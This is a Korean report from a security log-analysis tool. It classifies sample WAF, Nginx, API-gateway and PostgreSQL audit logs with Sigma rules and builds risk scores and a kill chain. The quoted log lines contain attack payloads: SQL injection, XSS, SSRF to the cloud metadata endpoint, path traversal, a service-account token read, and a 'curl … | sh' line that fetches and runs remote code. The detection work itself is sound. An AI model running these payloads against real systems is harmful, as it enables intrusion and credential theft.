# 샘플로그 장비별 수집·분석 리포트

- 생성 시각: 2026-12-28T17:25:12.939Z
- 분석 실행: 운영(prod) `/api/analyze-logs` 실제 파이프라인 (세션: admin@certlab.work / tenant: certlab)
- 분석 엔진: Sigma 규칙 + 로컬 휴리스틱 폴백 (GEMINI_API_KEY 미설정 — F09/design-by-intent)
- 영속화: `/api/persist/events` 저장 완료(검증 포함) — 운영 UI 대시보드/리포트에서 동일 이벤트 조회 가능

## 0. 요약 (결론)

- **5개 샘플 파일 24줄 → 이벤트 24건 생성·영속화** (배치 2개: 장비별 커넥터 12건 + 이기종 혼합 12건)
- 활성 20건 / 오탐·노이즈 억제 4건
- 탐지 근거: Sigma 규칙 매칭 12건, 로컬 휴리스틱 12건
- 킬체인 인시던트 1건 (최고 종합 점수 96)
- 조직 Risk Score (샘플 집합 기준 2026-12-09 00:59 UTC): **46.3 · 주의 (30 ~ 59)**, 24h: 46.3 · 주의 (30 ~ 59)
- 조직 Risk Score (실제 현재 기준): 24h 0.0 · 168h 0.0 · 전체 0.0 — 168h 윈도우는 샘플 시각 초과로 0건 반영

## 1. 수집 개요 (파일 → 장비 커넥터)

| 샘플 파일 | 커넥터 | 소스 타입 | 장비 카테고리 | 포맷 | 이벤트 수 | 억제 |
| --- | --- | --- | --- | --- | --- | --- |
| waf_sample.cef | COL-SMP-WAF-01 | WAF | 단일 보안장비 | cef | 3 | 0 |
| api_gateway.jsonl | COL-SMP-APIGW-02 | WAF | 단일 보안장비 | json | 3 | 1 |
| nginx_access.clf | COL-SMP-NGINX-03 | Nginx | 서버/클라우드 | clf | 3 | 1 |
| pgaudit_sample.csv | COL-SMP-DB-04 | DB-Audit | 데이터베이스 | csv | 3 | 1 |
| mixed_security.txt | (rawLogs 직접 업로드) | Nginx, WAF, Network-Flow, SIEM-CEF | 서버/클라우드, 단일 보안장비, 네트워크 장비, SIEM 장비 | auto | 12 | 1 |

> 이기종 혼합 파일은 connectorEntries의 `forcedDeviceCategory`가 라인별 장비 분류를 덮어쓰는 서버 동작(app.ts) 때문에, 제품의 원본 이기종 업로드 경로(rawLogs + `auto-heterogeneous`)로 수집했다. 따라서 라인별 소스 타입/장비 카테고리가 정확히 분류된다.

## 2. 장비별 분석 상세

### 2.1 WAF (CEF) — 단일 보안장비

- 파일: `sample_logs/waf_sample.cef` · 이벤트 3건
- 라인별 장비 분류: 단일 보안장비 3건

| 이벤트 ID | 시각 | 소스/벤더 | 공격 | ATT&CK | 전술 | CAPEC | CWE | 신뢰도 | 심각도 | 자산위험 | 매칭근거 | 억제 | 공격자 IP | 표적 자산 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| EVT-7084CE1E | 2026-12-08T08:43:37.818Z | WAF / WAF | T1021 | Remote Services | TA0008 측면 이동 | CAPEC-555 | CWE-287 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 198.51.100.7 | 10.0.0.10 |
| EVT-BF630FED | 2026-12-08T17:27:15.636Z | WAF / WAF | T1552 | Unsecured Credentials | TA0006 자격 증명 접근 | CAPEC-664 | CWE-918 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 192.0.2.44 | 10.0.0.11 |
| EVT-FA757D53 | 2026-12-08T23:59:59.000Z | WAF / WAF | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 203.0.113.10 | 10.0.0.10 |

이벤트별 근거(마스크드 원문 + 분석 사유):

- **EVT-7084CE1E** (2026-12-08T08:43:37.818Z)
  ```
  CEF:0|ThreatGraph|WAF|1.0|XSS-1002|Cross-Site Scripting|6|src=198.51.100.7 dst=10.0.0.10 dpt=443 request=GET /comment?body=<svg onload=alert(1)>
  ```
  사유: Sigma 시그니처(NGFW / IPS Exploit Signature & Lateral Port Sweep) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-BF630FED** (2026-12-08T17:27:15.636Z)
  ```
  CEF:0|ThreatGraph|WAF|1.0|SSRF-1003|Server Side Request Forgery|8|src=192.0.2.44 dst=10.0.0.11 dpt=8080 request=GET /fetch?url=http://169.254.169.254/latest/meta-data/
  ```
  사유: Sigma 시그니처(SSRF Cloud Metadata (169.254.169.254) Access Attempt) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-FA757D53** (2026-12-08T23:59:59.000Z)
  ```
  CEF:0|ThreatGraph|WAF|1.0|SQLI-1001|SQL Injection Attempt|8|src=203.0.113.10 dst=10.0.0.10 dpt=443 request=GET /search?q=1 UNION SELECT username,password FROM users--
  ```
  사유: Sigma 시그니처(SQL Injection Union/Boolean Probe in WAF HTTP Payload) 단독 매칭: Gemini 없이 로컬 룰로 분류함.

### 2.2 API Gateway WAF (JSON) — 단일 보안장비

- 파일: `sample_logs/api_gateway.jsonl` · 이벤트 3건
- 라인별 장비 분류: 단일 보안장비 3건

| 이벤트 ID | 시각 | 소스/벤더 | 공격 | ATT&CK | 전술 | CAPEC | CWE | 신뢰도 | 심각도 | 자산위험 | 매칭근거 | 억제 | 공격자 IP | 표적 자산 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| EVT-639BC1B8 | 2026-12-08T03:05:00Z | WAF / WAF | T1552 | Unsecured Credentials | TA0006 자격 증명 접근 | CAPEC-664 | CWE-918 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 192.0.2.44 | 169.254.169.254 |
| EVT-84072F7B | 2026-12-08T04:00:00Z | WAF / WAF |  |  | - |  |  | 90 | 1.0 | 2.9 | Local Heuristic | 억제됨 | 203.0.113.99 | API Gateway WAF |
| EVT-A6D29F8A | 2026-12-08T01:22:00Z | WAF / WAF | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 88 | 8.5 | 18.7 | Local Heuristic | 노출 | 203.0.113.10 | API Gateway WAF |

이벤트별 근거(마스크드 원문 + 분석 사유):

- **EVT-639BC1B8** (2026-12-08T03:05:00Z)
  ```
  2026-12-08T03:05:00Z api-gw-01 192.0.2.44 8080 GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/
  ```
  사유: Sigma 시그니처(SSRF Cloud Metadata (169.254.169.254) Access Attempt) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-84072F7B** (2026-12-08T04:00:00Z) — 억제: 정상 헬스체크/정적 리소스 패턴으로 판정되어 억제됨
  ```
  2026-12-08T04:00:00Z api-gw-01 203.0.113.99 443 GET /healthz HTTP/1.1 200 OK
  ```
  사유: 정상 헬스체크/정적 리소스 패턴으로 판정되어 오탐 억제 대상입니다.
- **EVT-A6D29F8A** (2026-12-08T01:22:00Z)
  ```
  2026-12-08T01:22:00Z api-gw-01 203.0.113.10 8080 POST /login body=admin' OR '1'='1
  ```
  사유: SQL 삽입 시그니처(UNION SELECT/OR 1=1/시간 지연)가 탐지되어 공개 웹 취약점 악용으로 분류됨.

### 2.3 Nginx (CLF) — 서버/클라우드

- 파일: `sample_logs/nginx_access.clf` · 이벤트 3건
- 라인별 장비 분류: 서버/클라우드 3건

| 이벤트 ID | 시각 | 소스/벤더 | 공격 | ATT&CK | 전술 | CAPEC | CWE | 신뢰도 | 심각도 | 자산위험 | 매칭근거 | 억제 | 공격자 IP | 표적 자산 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| EVT-25B5E267 | 2026-12-08T02:10:54.455Z | Nginx / Nginx | UNKNOWN | UNKNOWN | UNKNOWN UNKNOWN | UNKNOWN | UNKNOWN | 0 | 0.0 | 0.0 | Local Heuristic | 노출 | 203.0.113.10 | Nginx |
| EVT-665CAAF0 | 2026-12-08T06:32:43.364Z | Nginx / Nginx |  |  | - |  |  | 90 | 1.0 | 2.9 | Local Heuristic | 억제됨 | 203.0.113.99 | Nginx |
| EVT-DD351126 | 2026-12-08T19:38:10.091Z | Nginx / Nginx | T1083 | File & Directory Discovery | TA0007 탐색 | CAPEC-126 | CWE-22 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 198.51.100.7 | Nginx |

이벤트별 근거(마스크드 원문 + 분석 사유):

- **EVT-25B5E267** (2026-12-08T02:10:54.455Z)
  ```
  203.0.113.10 - - [08/Dec/2026:01:05:00 +0000] "GET /search?q=1%20UNION%20SELECT%20password%20FROM%20users-- HTTP/1.1" 403 512
  ```
  사유: 시그니처 미매칭: 공격 근거가 없어 UNKNOWN으로 반환했습니다. 위험도 점수와 킬체인 형성에서 제외되며 분석가 검토 목록에 노출됩니다.
- **EVT-665CAAF0** (2026-12-08T06:32:43.364Z) — 억제: 정상 헬스체크/정적 리소스 패턴으로 판정되어 억제됨
  ```
  203.0.113.99 - - [08/Dec/2026:04:00:00 +0000] "GET /healthz HTTP/1.1" 200 2
  ```
  사유: 정상 헬스체크/정적 리소스 패턴으로 판정되어 오탐 억제 대상입니다.
- **EVT-DD351126** (2026-12-08T19:38:10.091Z)
  ```
  198.51.100.7 - - [08/Dec/2026:02:40:00 +0000] "GET /../../../../etc/passwd HTTP/1.1" 400 180
  ```
  사유: Sigma 시그니처(Path Traversal or Web Shell Upload Probe) 단독 매칭: Gemini 없이 로컬 룰로 분류함.

### 2.4 PostgreSQL pgaudit (CSV) — 데이터베이스

- 파일: `sample_logs/pgaudit_sample.csv` · 이벤트 3건
- 라인별 장비 분류: 데이터베이스 3건

| 이벤트 ID | 시각 | 소스/벤더 | 공격 | ATT&CK | 전술 | CAPEC | CWE | 신뢰도 | 심각도 | 자산위험 | 매칭근거 | 억제 | 공격자 IP | 표적 자산 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| EVT-01E28FFC | 2026-12-08T20:00:00Z | DB-Audit / DB-Audit |  |  | - |  |  | 90 | 1.0 | 2.9 | Local Heuristic | 억제됨 | 203.0.113.10 | PostgreSQL pgaudit |
| EVT-77336224 | 2026-12-08T11:30:00Z | DB-Audit / DB-Audit | UNKNOWN | UNKNOWN | UNKNOWN UNKNOWN | UNKNOWN | UNKNOWN | 0 | 0.0 | 0.0 | Local Heuristic | 노출 | 203.0.113.10 | PostgreSQL pgaudit |
| EVT-EA2931E8 | 2026-12-08T05:00:00Z | DB-Audit / DB-Audit | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | (미상) | 10.0.0.15 |

이벤트별 근거(마스크드 원문 + 분석 사유):

- **EVT-01E28FFC** (2026-12-08T20:00:00Z) — 억제: 정상 헬스체크/정적 리소스 패턴으로 판정되어 억제됨
  ```
  2026-12-08T20:00:00Z db-prod-01 203.0.113.10 "AUDIT: SESSION 16 1 READ GET /metrics HTTP/1.1 200 OK"
  ```
  사유: 정상 헬스체크/정적 리소스 패턴으로 판정되어 오탐 억제 대상입니다.
- **EVT-77336224** (2026-12-08T11:30:00Z)
  ```
  2026-12-08T11:30:00Z db-prod-01 203.0.113.10 "AUDIT: SESSION 15 1 READ contact=[EMAIL_MASKED] authorization=Bearer [JWT_MASKED]"
  ```
  사유: 시그니처 미매칭: 공격 근거가 없어 UNKNOWN으로 반환했습니다. 위험도 점수와 킬체인 형성에서 제외되며 분석가 검토 목록에 노출됩니다.
- **EVT-EA2931E8** (2026-12-08T05:00:00Z)
  ```
  2026-12-08T05:00:00Z db-prod-01 10.0.0.15 "AUDIT: SESSION 14 1 READ SELECT * FROM audit WHERE query LIKE '%union select%'"
  ```
  사유: Sigma 시그니처(SQL Injection Union/Boolean Probe in WAF HTTP Payload) 단독 매칭: Gemini 없이 로컬 룰로 분류함.

### 2.5 이기종 혼합 스트림 (auto-heterogeneous 라인별 라우팅)

- 파일: `sample_logs/mixed_security.txt` · 이벤트 12건
- 라인별 장비 분류: 서버/클라우드 4건, 단일 보안장비 6건, 네트워크 장비 1건, SIEM 장비 1건

| 이벤트 ID | 시각 | 소스/벤더 | 공격 | ATT&CK | 전술 | CAPEC | CWE | 신뢰도 | 심각도 | 자산위험 | 매칭근거 | 억제 | 공격자 IP | 표적 자산 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- | --- |
| EVT-0FD81B6D | 2026-12-08T01:40:00Z | Nginx / Nginx Web Server | UNKNOWN | UNKNOWN | UNKNOWN UNKNOWN | UNKNOWN | UNKNOWN | 0 | 0.0 | 0.0 | Local Heuristic | 노출 | 10.0.0.15 | 10.0.0.40 |
| EVT-137D2976 | 2026-12-08T01:45:00Z | WAF / Cloudflare / ModSecurity WAF | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 203.0.113.50 | 10.0.0.10 |
| EVT-17F2E621 | 2026-12-08T01:00:00Z | WAF / Cloudflare / ModSecurity WAF | UNKNOWN | UNKNOWN | UNKNOWN UNKNOWN | UNKNOWN | UNKNOWN | 0 | 0.0 | 0.0 | Local Heuristic | 노출 | 203.0.113.50 | 10.0.0.10 |
| EVT-22E9C984 | 2026-12-08T01:15:00Z | WAF / Cloudflare / ModSecurity WAF | T1083 | File & Directory Discovery | TA0007 탐색 | CAPEC-126 | CWE-22 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 198.51.100.20 | 10.0.0.10 |
| EVT-30D132D1 | 2026-12-08T01:25:00Z | Nginx / Nginx Web Server | T1059 | Command & Scripting Interpreter | TA0002 실행 | CAPEC-88 | CWE-78 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 203.0.113.50 | 10.0.0.11 |
| EVT-4B7650B6 | 2026-12-08T01:35:00Z | Nginx / Nginx Web Server |  |  | - |  |  | 90 | 1.0 | 2.9 | Local Heuristic | 억제됨 | 203.0.113.99 | 10.0.0.10 |
| EVT-4EC17C63 | 2026-12-08T01:05:00Z | WAF / Cloudflare / ModSecurity WAF | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 203.0.113.50 | 10.0.0.10 |
| EVT-5C42E5F4 | 2026-12-08T01:30:00Z | Nginx / Nginx Web Server | T1110 | Brute Force | TA0006 자격 증명 접근 | CAPEC-49 | CWE-307 | 80 | 6.5 | 13.0 | Local Heuristic | 노출 | 192.0.2.70 | 10.0.0.20 |
| EVT-614A8434 | 2026-12-08T01:50:00Z | Network-Flow / Core Switch & DNS | T1046 | T1046 | TA0007 탐색 | CAPEC-300 | CWE-200 | 70 | 5.0 | 8.8 | Local Heuristic | 노출 | 192.0.2.70 | 10.0.0.40 |
| EVT-AA039216 | 2026-12-08T01:20:00Z | WAF / Cloudflare / ModSecurity WAF | T1552 | Unsecured Credentials | TA0006 자격 증명 접근 | CAPEC-664 | CWE-918 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 192.0.2.70 | 10.0.0.11 |
| EVT-C7D502A3 | 2026-12-08T21:49:04.545Z | SIEM-CEF / Enterprise SIEM | T1190 | Exploit Public-Facing Application | TA0001 초기 침투 | CAPEC-66 | CWE-89 | 92 | 7.5 | 17.3 | Sigma Rule | 노출 | 203.0.113.50 | 10.0.0.11 |
| EVT-DA8FE54E | 2026-12-08T01:10:00Z | WAF / Cloudflare / ModSecurity WAF | T1059.007 | T1059.007 | TA0002 실행 | CAPEC-63 | CWE-79 | 82 | 6.5 | 13.3 | Local Heuristic | 노출 | 198.51.100.20 | 10.0.0.10 |

이벤트별 근거(마스크드 원문 + 분석 사유):

- **EVT-0FD81B6D** (2026-12-08T01:40:00Z)
  ```
  2026-12-08T01:40:00Z k8s-audit src=10.0.0.15 dst=10.0.0.40 dpt=6443 msg="kubectl exec pod/runner -- cat /var/run/secrets/kubernetes.io/serviceaccount/token"
  ```
  사유: 시그니처 미매칭: 공격 근거가 없어 UNKNOWN으로 반환했습니다. 위험도 점수와 킬체인 형성에서 제외되며 분석가 검토 목록에 노출됩니다.
- **EVT-137D2976** (2026-12-08T01:45:00Z)
  ```
  2026-12-08T01:45:00Z edge-waf src=203.0.113.50 dst=10.0.0.10 dpt=443 msg="GET /products?id=1' AND SLEEP(5)--"
  ```
  사유: Sigma 시그니처(SQL Injection Union/Boolean Probe in WAF HTTP Payload) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-17F2E621** (2026-12-08T01:00:00Z)
  ```
  2026-12-08T01:00:00Z edge-waf src=203.0.113.50 dst=10.0.0.10 dpt=443 msg="nikto scan detected"
  ```
  사유: 시그니처 미매칭: 공격 근거가 없어 UNKNOWN으로 반환했습니다. 위험도 점수와 킬체인 형성에서 제외되며 분석가 검토 목록에 노출됩니다.
- **EVT-22E9C984** (2026-12-08T01:15:00Z)
  ```
  2026-12-08T01:15:00Z edge-waf src=198.51.100.20 dst=10.0.0.10 dpt=443 msg="GET /../../../../etc/passwd HTTP/1.1"
  ```
  사유: Sigma 시그니처(Path Traversal or Web Shell Upload Probe) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-30D132D1** (2026-12-08T01:25:00Z)
  ```
  2026-12-08T01:25:00Z api-gw src=203.0.113.50 dst=10.0.0.11 dpt=8080 msg="POST /preview; curl http://198.51.100.9/a.sh | sh"
  ```
  사유: Sigma 시그니처(Suspicious Shell Execution & Ingress Tool Download) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-4B7650B6** (2026-12-08T01:35:00Z) — 억제: 정상 헬스체크/정적 리소스 패턴으로 판정되어 억제됨
  ```
  2026-12-08T01:35:00Z nginx src=203.0.113.99 dst=10.0.0.10 dpt=443 msg="GET /healthz HTTP/1.1 200 OK"
  ```
  사유: 정상 헬스체크/정적 리소스 패턴으로 판정되어 오탐 억제 대상입니다.
- **EVT-4EC17C63** (2026-12-08T01:05:00Z)
  ```
  2026-12-08T01:05:00Z edge-waf src=203.0.113.50 dst=10.0.0.10 dpt=443 msg="GET /search?q=1 UNION SELECT password FROM users--"
  ```
  사유: Sigma 시그니처(SQL Injection Union/Boolean Probe in WAF HTTP Payload) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-5C42E5F4** (2026-12-08T01:30:00Z)
  ```
  2026-12-08T01:30:00Z admin-gw src=192.0.2.70 dst=10.0.0.20 dpt=22 msg="Failed password for root from 192.0.2.70 port 55221 ssh2"
  ```
  사유: 반복 인증 실패 로그가 탐지되어 무차별 대입 공격으로 분류됨.
- **EVT-614A8434** (2026-12-08T01:50:00Z)
  ```
  2026-12-08T01:50:00Z netflow src=192.0.2.70 dst=10.0.0.40 dpt=6443 msg="connection refused while probing port 6443"
  ```
  사유: 스캐너/연결 거부 패턴이 탐지되어 네트워크 서비스 탐색으로 분류됨.
- **EVT-AA039216** (2026-12-08T01:20:00Z)
  ```
  2026-12-08T01:20:00Z api-gw src=192.0.2.70 dst=10.0.0.11 dpt=8080 msg="GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/"
  ```
  사유: Sigma 시그니처(SSRF Cloud Metadata (169.254.169.254) Access Attempt) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-C7D502A3** (2026-12-08T21:49:04.545Z)
  ```
  CEF:0|ThreatGraph|WAF|1.0|SQLI|SQL Injection|8|src=203.0.113.50 dst=10.0.0.11 dpt=8080 request=GET /x?id=1 UNION SELECT 1--
  ```
  사유: Sigma 시그니처(SQL Injection Union/Boolean Probe in WAF HTTP Payload) 단독 매칭: Gemini 없이 로컬 룰로 분류함.
- **EVT-DA8FE54E** (2026-12-08T01:10:00Z)
  ```
  2026-12-08T01:10:00Z edge-waf src=198.51.100.20 dst=10.0.0.10 dpt=443 msg="GET /comment?body=<svg onload=alert(1)>"
  ```
  사유: 스크립트/이벤트 핸들러 페이로드가 탐지되어 교차 사이트 스크립팅으로 분류됨.

## 3. 킬체인 인시던트 (전체)

### 3.1 연쇄 공격 체인 감지 (2단계 전술 연계) — `KC-8FB236E7F546`

| 종합 점수 | 심각도 | 상태 | 공격자 IP | 영향 자산 | 전술 단계 수 |
| --- | --- | --- | --- | --- | --- |
| 96 | critical | Active | 198.51.100.20 | 10.0.0.10 | 2 |

| 단계 | 전술 | ATT&CK | CAPEC | 이벤트 | 시각 |
| --- | --- | --- | --- | --- | --- |
| 1 | TA0002 실행 | T1059.007 | CAPEC-63 | EVT-DA8FE54E | 2026-12-08T01:10:00Z |
| 2 | TA0007 탐색 | T1083 | CAPEC-126 | EVT-22E9C984 | 2026-12-08T01:15:00Z |

권장 조치: 즉시 공격 IP(198.51.100.20) Egress/Ingress 차단, 관련 자격 증명 회전 및 영향 자산(10.0.0.10) 격리 검토가 필요합니다.

## 4. 조직 위험도 점수

| 기준 | now | 구간 | Risk Score | 등급 | 반영/전체 | 조치 |
| --- | --- | --- | --- | --- | --- | --- |
| 실제 현재 · 24h | 2026-12-28T17:25:12.939Z | 24 | 0.0 | 안전 | 0/24 | 정상 모니터링 유지 |
| 실제 현재 · 168h | 2026-12-28T17:25:12.939Z | 168 | 0.0 | 안전 | 0/24 | 정상 모니터링 유지 |
| 실제 현재 · 전체 | 2026-12-28T17:25:12.939Z | 전체 | 0.0 | 안전 | 16/24 | 정상 모니터링 유지 |
| 샘플 기준 · 24h | 2026-12-09T00:59:59.000Z | 24 | 46.3 | 주의 | 16/24 | 의심 IP·공격 유형 추이 확인 |
| 샘플 기준 · 168h | 2026-12-09T00:59:59.000Z | 168 | 46.3 | 주의 | 16/24 | 의심 IP·공격 유형 추이 확인 |

- 등급 체계: SAFE 0~29(안전) · CAUTION 30~59(주의) · WARNING 60~79(경계) · CRITICAL 80~100(위험)
- 샘플 집합 기준 = 이벤트 최대 시각+1h(2026-12-09 00:59 UTC). 실제 현재 기준 168h 결과가 0건인 이유: 샘플 시각(2026-12-08)이 168시간(7일)을 초과 — 엔진의 시간 창 필터가 정상 동작한 결과임

## 5. 탐지 규칙 출처 (Sigma)

| 규칙 ID | 제목 | 저작자 | 라이선스 | 출처 | 레벨 |
| --- | --- | --- | --- | --- | --- |
| SIG-WAF-001 | SQL Injection Union/Boolean Probe in WAF HTTP Payload | ThreatGraph SecOps | MIT | https://github.com/kjh9171/cert_ThreatGraph-SecOps | high |
| SIG-WAF-002 | SSRF Cloud Metadata (169.254.169.254) Access Attempt | ThreatGraph SecOps | MIT | https://github.com/kjh9171/cert_ThreatGraph-SecOps | critical |
| SIG-LIN-003 | Suspicious Shell Execution & Ingress Tool Download | ThreatGraph SecOps | MIT | https://github.com/kjh9171/cert_ThreatGraph-SecOps | critical |
| SIG-NGX-006 | Path Traversal or Web Shell Upload Probe | ThreatGraph SecOps | MIT | https://github.com/kjh9171/cert_ThreatGraph-SecOps | medium |
| SIG-FW-007 | NGFW / IPS Exploit Signature & Lateral Port Sweep | ThreatGraph SecOps | MIT | https://github.com/kjh9171/cert_ThreatGraph-SecOps | high |

## 6. 산출물 목록 및 재현 방법

| 파일 | 내용 |
| --- | --- |
| reports/sample_ingestion/secops-summary.csv | 요약 CSV (24건) — ReportsView 스키마·인코딩 동일, event_score는 샘플 집합 기준 |
| reports/sample_ingestion/risk_report.md | 조직 보안 위험 평가 리포트 (RiskReportView 7개 섹션 미러) |
| reports/sample_ingestion/analysis_report.md | 이 문서 — 장비별 수집·분석 상세 |
| reports/sample_ingestion/raw_events.json | 분석 이벤트 전체 + 배치 요약 (영속화된 payload와 동일) |
| reports/sample_ingestion/kill_chains.json | 킬체인 인시던트 전체 (상관분석 엔진 산출) |
| reports/sample_ingestion/api_responses/*.json | 운영 API 실제 응답 원본 (analyze_devices / analyze_mixed / persisted_labels) |

재현:

```bash
PROD_ADMIN_EMAIL=... PROD_ADMIN_PASSWORD=... npx tsx scripts/ingest_sample_logs.ts
npx tsx scripts/generate_sample_reports.ts
```
